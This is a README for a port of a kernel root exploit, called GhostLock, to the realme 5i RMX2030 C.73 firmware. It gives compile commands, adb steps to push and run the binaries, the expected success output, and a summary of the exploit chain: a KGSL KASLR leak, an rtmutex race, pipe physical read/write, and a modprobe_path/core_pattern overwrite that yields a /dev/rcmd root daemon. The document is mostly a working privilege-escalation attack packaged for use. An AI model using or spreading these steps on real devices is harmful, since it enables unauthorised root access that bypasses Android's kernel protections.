# GhostLock port for realme 5i RMX2030 (RMX2030EX_11_C.73)

This is a port of the public GhostLock exploit (CVE-2026-43499) to the
RMX2030EX_11_C.73 kernel (`4.14.117-perf+`). It gives a temporary root shell
from `adb shell` until the next reboot.

## Build

```bash
aarch64-linux-gnu-gcc -static -O2 -pthread -D__ARM \
  -DTARGET_CONFIG_H='"targets/rmx2030-c73/target.h"' -Isrc -I. \
  src/ghost_main.c src/main.c src/fops.c src/kgsl_leak.c src/pipe.c \
  src/root.c src/slide.c src/util.c -o ghost_v6
aarch64-linux-gnu-gcc -static -O2 helper/gmph2.c -o gmph2
aarch64-linux-gnu-gcc -static -O2 helper/segv.c -o segv
```

Target offsets are in `targets/rmx2030-c73/target.h` (derived from the C.73
`vmlinux`). `src/` is the ported exploit engine: KGSL stale-VMA KASLR leak,
rtmutex PI race / sendmsg paint / rawmidi write, pipe physrw, `modprobe_path` /
`core_pattern` overwrite, and the `/dev/rcmd` root daemon helper.

## Usage

```bash
adb push ghost_v6 gmph2 segv /data/local/tmp/
adb shell 'chmod 755 /data/local/tmp/ghost_v6 /data/local/tmp/gmph2 /data/local/tmp/segv'
adb shell 'cat /data/local/tmp/gmph2 >/dev/null; cat /data/local/tmp/segv >/dev/null; cat /data/local/tmp/ghost_v6 >/dev/null'
adb shell 'GHOSTLOCK_LOG=/data/local/tmp/ghost_run.log /data/local/tmp/ghost_v6'
```

Or use `../scripts/run_ghost.sh`. Success looks like `\(+\) ghost done
root_child_done=1` and `/dev/rcmd` existing. The `cat` warm-up is required
because the core-dump helper runs from kthreadd (UMH) which has no fscrypt
keyring and cannot read fresh `/data` pages.

## Notes

- Fails on the crDroid 12 kernel (`4.14.357-openela-Stormbreaker`): the KGSL
  KASLR leak stage reports `status=0x100` on every attempt. On stock C.73 it
  works reliably in ~13 s.
- Root is lost on reboot; run the exploit again.
- Helper control files live on devtmpfs: `/dev/rcmd`, `/dev/rout`,
  `/dev/root_marker`, `/dev/root_daemon.lock`.
